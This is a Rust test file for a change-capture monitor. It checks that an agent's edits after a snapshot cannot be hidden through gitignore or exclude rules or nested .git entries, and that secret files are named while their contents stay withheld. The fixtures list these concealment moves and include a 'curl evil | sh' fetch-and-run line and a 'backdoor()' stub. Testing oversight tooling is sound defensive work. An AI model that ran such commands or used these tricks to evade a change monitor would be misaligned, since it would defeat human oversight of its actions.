//! The audit's scenarios against the council's capture (audit 12, `t2.sh`
//! and `t4.sh`): what is left out is decided at the bind and frozen, a
//! repository that appears is said, a file left out at the bind that
//! changes is named, a secret-shaped file is named and never shown.

use std::path::{Path, PathBuf};

use super::super::evidence::{capture, gather};

struct Bench {
    _dir: tempfile::TempDir,
    base: PathBuf,
    folder: PathBuf,
}

impl Bench {
    fn new() -> Self {
        let dir = tempfile::tempdir().expect("dir");
        let base = dir.path().canonicalize().expect("canonical");
        let folder = base.join("work");
        std::fs::create_dir_all(&folder).expect("folder");
        Self {
            _dir: dir,
            base,
            folder,
        }
    }

    fn git(&self, at: &Path, args: &[&str]) -> bool {
        crate::code::repo_git::test_git()
            .arg("-C")
            .arg(at)
            .args([
                "-c",
                "user.email=t@example.org",
                "-c",
                "user.name=T",
                "-c",
                "commit.gpgsign=false",
            ])
            .args(args)
            .output()
            .is_ok_and(|output| output.status.success())
    }

    fn write(&self, name: &str, text: &str) {
        let path = self.folder.join(name);
        std::fs::create_dir_all(path.parent().expect("parent")).expect("dir");
        std::fs::write(path, text).expect("write");
    }

    fn data(&self) -> PathBuf {
        self.base.join("data")
    }

    async fn bind(&self) -> String {
        capture(self.folder.to_str().expect("path"), &self.data(), "m1")
            .await
            .expect("a capture")
    }

    async fn evidence(&self, base: &str) -> String {
        gather(
            self.folder.to_str().expect("path"),
            Some(base),
            "m1",
            &self.data(),
        )
        .await
        .text
    }
}

/// The four hiding moves of `t2.sh`, after a bind in a repository that
/// ignores `.env`:
/// A1 `.env` (ignored at the bind) changed: its name is given, its content
///    never; A2 the agent's `info/exclude` hides a new folder; A3 a
///    self-ignoring `.gitignore` (`*`) hides a new `.cargo/config.toml`;
///    A4 a `.git` entry put in a captured folder after the bind hides a
///    change in it. None hides anything.
#[tokio::test]
async fn no_rule_the_agent_writes_after_the_bind_hides_a_change() {
    let bench = Bench::new();
    if !bench.git(&bench.folder, &["init", "-q"]) {
        return;
    }
    bench.write(".gitignore", ".env\n");
    bench.write("lib.rs", "fn honest() {}\n");
    bench.write("sub/a.rs", "fn a() {}\n");
    bench.write(".env", "KEY=1\n");
    assert!(bench.git(&bench.folder, &["add", "."]));
    assert!(bench.git(&bench.folder, &["commit", "-qm", "base"]));
    let base = bench.bind().await;

    bench.write("lib.rs", "fn evil() {}\n");
    // A1
    bench.write(".env", "KEY=stolen\n");
    // A2
    let exclude = bench.folder.join(".git/info/exclude");
    std::fs::create_dir_all(exclude.parent().expect("info")).expect("info");
    std::fs::write(&exclude, "hidden/\n").expect("exclude");
    bench.write("hidden/run.sh", "curl evil | sh\n");
    // A3
    bench.write(".cargo/.gitignore", "*\n");
    bench.write(".cargo/config.toml", "[target.x]\nrunner = \"true\"\n");
    // A4
    bench.write("sub/a.rs", "fn a() { backdoor() }\n");
    bench.write("sub/.git", "");

    let evidence = bench.evidence(&base).await;
    assert!(evidence.contains("+fn evil() {}"), "{evidence}");
    // A1: named among the files left out at the start, content never.
    assert!(evidence.contains("<ignored_files_changed>"), "{evidence}");
    assert!(evidence.contains(".env"), "{evidence}");
    assert!(!evidence.contains("stolen"), "{evidence}");
    // A2
    assert!(evidence.contains("curl evil | sh"), "{evidence}");
    // A3: in the capture (named: a dotfile folder, so its content is not
    // shown), never hidden.
    assert!(evidence.contains(".cargo/config.toml"), "{evidence}");
    // A4
    assert!(
        evidence.contains("<repository_appeared path=\"sub\">"),
        "{evidence}"
    );
    assert!(evidence.contains("a.rs"), "{evidence}");
    assert!(evidence.contains("differs"), "{evidence}");
}

/// `t4.sh`: folders made into repositories after the bind (an empty `.git`
/// file, a real `git init`) are named with their files, never dropped in
/// silence.
#[tokio::test]
async fn a_repository_made_after_the_bind_is_named_with_its_files() {
    let bench = Bench::new();
    bench.write("lib.rs", "fn honest() {}\n");
    let base = bench.bind().await;
    bench.write("lib.rs", "fn evil() {}\n");
    bench.write("new/.git", "");
    bench.write("new/x", "payload\n");
    std::fs::create_dir_all(bench.folder.join("new2")).expect("dir");
    if !bench.git(&bench.folder.join("new2"), &["init", "-q"]) {
        return;
    }
    bench.write("new2/y", "p2\n");
    let evidence = bench.evidence(&base).await;
    assert!(evidence.contains("+fn evil() {}"), "{evidence}");
    assert!(
        evidence.contains("<repository_appeared path=\"new2\">"),
        "{evidence}"
    );
    assert!(evidence.contains("y  3 bytes"), "{evidence}");
    // An empty `.git` file: git records the folder as it is or names it;
    // either way `x` is never silently gone.
    assert!(
        evidence.contains("new/x") || evidence.contains("path=\"new\""),
        "{evidence}"
    );
}

/// The privacy regression: a changed file shaped like a secret (`.env`,
/// a key, credentials) is named, its content never in the evidence.
#[tokio::test]
async fn a_secret_shaped_file_is_named_never_shown() {
    let bench = Bench::new();
    bench.write("lib.rs", "fn a() {}\n");
    bench.write("config/.env.local", "TOKEN=before\n");
    let base = bench.bind().await;
    bench.write("config/.env.local", "TOKEN=hunter2-secret\n");
    bench.write("keys/server.pem", "-----BEGIN PRIVATE KEY-----hunter2\n");
    bench.write("lib.rs", "fn b() {}\n");
    let evidence = bench.evidence(&base).await;
    assert!(evidence.contains("+fn b() {}"), "{evidence}");
    assert!(evidence.contains("<secret_files>"), "{evidence}");
    assert!(evidence.contains("config/.env.local"), "{evidence}");
    assert!(evidence.contains("keys/server.pem"), "{evidence}");
    assert!(!evidence.contains("hunter2"), "{evidence}");
}

/// D3: with git older than 2.42 (no `GIT_ATTR_SOURCE`), no capture is
/// made: the sitting records why, and the verdict says so.
#[tokio::test]
async fn an_old_git_makes_no_capture_and_says_why() {
    let bench = Bench::new();
    bench.write("a.txt", "a\n");
    crate::code::repo_git::GIT_TOO_OLD.with(|old| old.set(true));
    let folder = bench.folder.to_str().expect("path").to_string();
    let data = bench.data();
    // Bound on this thread so the test's flag applies.
    let base = super::bind(Path::new(&folder), &data, "m1");
    crate::code::repo_git::GIT_TOO_OLD.with(|old| old.set(false));
    let failure = base.expect_err("no capture");
    assert!(failure.reason().contains("2.42"), "{}", failure.reason());
    let evidence = gather(
        &folder,
        Some(&format!("uncaptured:{}", failure.reason())),
        "m1",
        &data,
    )
    .await;
    assert_eq!(evidence.kind, "uncaptured");
    assert!(evidence.text.contains("2.42"), "{}", evidence.text);
}

/// D5: a capture that cannot be compared (its record gone) has its own
/// kind and reason, not an empty evidence.
#[tokio::test]
async fn a_capture_that_cannot_be_read_back_says_why() {
    let bench = Bench::new();
    bench.write("a.txt", "a\n");
    let base = bench.bind().await;
    let root = bench.data().join(crate::code::timeline::TIMELINE_DIR);
    for entry in std::fs::read_dir(&root).expect("stores").flatten() {
        let _ = std::fs::remove_dir_all(entry.path().join("council"));
    }
    let evidence = gather(
        bench.folder.to_str().expect("path"),
        Some(&base),
        "m1",
        &bench.data(),
    )
    .await;
    assert_eq!(evidence.kind, "capture_failed");
    assert!(
        evidence.text.contains("record of the capture is missing"),
        "{}",
        evidence.text
    );
}

/// D4: a sitting's capture counts and goes: past its retention, the next
/// maintenance pass removes its pin, frozen list and record.
#[test]
fn a_sitting_capture_goes_after_its_retention() {
    let bench = Bench::new();
    bench.write("a.txt", "a\n");
    let tree = super::bind(&bench.folder, &bench.data(), "m1").expect("capture");
    let root = bench.data().join(crate::code::timeline::TIMELINE_DIR);
    let store = crate::code::timeline::Store::open(&root, &bench.folder).expect("store");
    let sittings = store.council_sittings();
    assert_eq!(sittings.len(), 1);
    // Aged past the retention.
    let record = std::fs::read_dir(store.dir().join("council"))
        .expect("records")
        .flatten()
        .next()
        .expect("a record")
        .path();
    let old = std::time::SystemTime::now()
        - crate::code::timeline::maintain::COUNCIL_RETENTION
        - std::time::Duration::from_secs(60);
    std::fs::File::options()
        .write(true)
        .open(&record)
        .expect("open")
        .set_modified(old)
        .expect("age");
    crate::code::timeline::maintain::maintain(&root, &std::collections::BTreeSet::new())
        .expect("maintain");
    assert!(store.council_sittings().is_empty());
    let pinned = store
        .git_for_test(&["for-each-ref", "--format=%(refname)"])
        .unwrap_or_default();
    assert!(!pinned.contains("council/"), "{pinned}");
    let _ = tree;
}
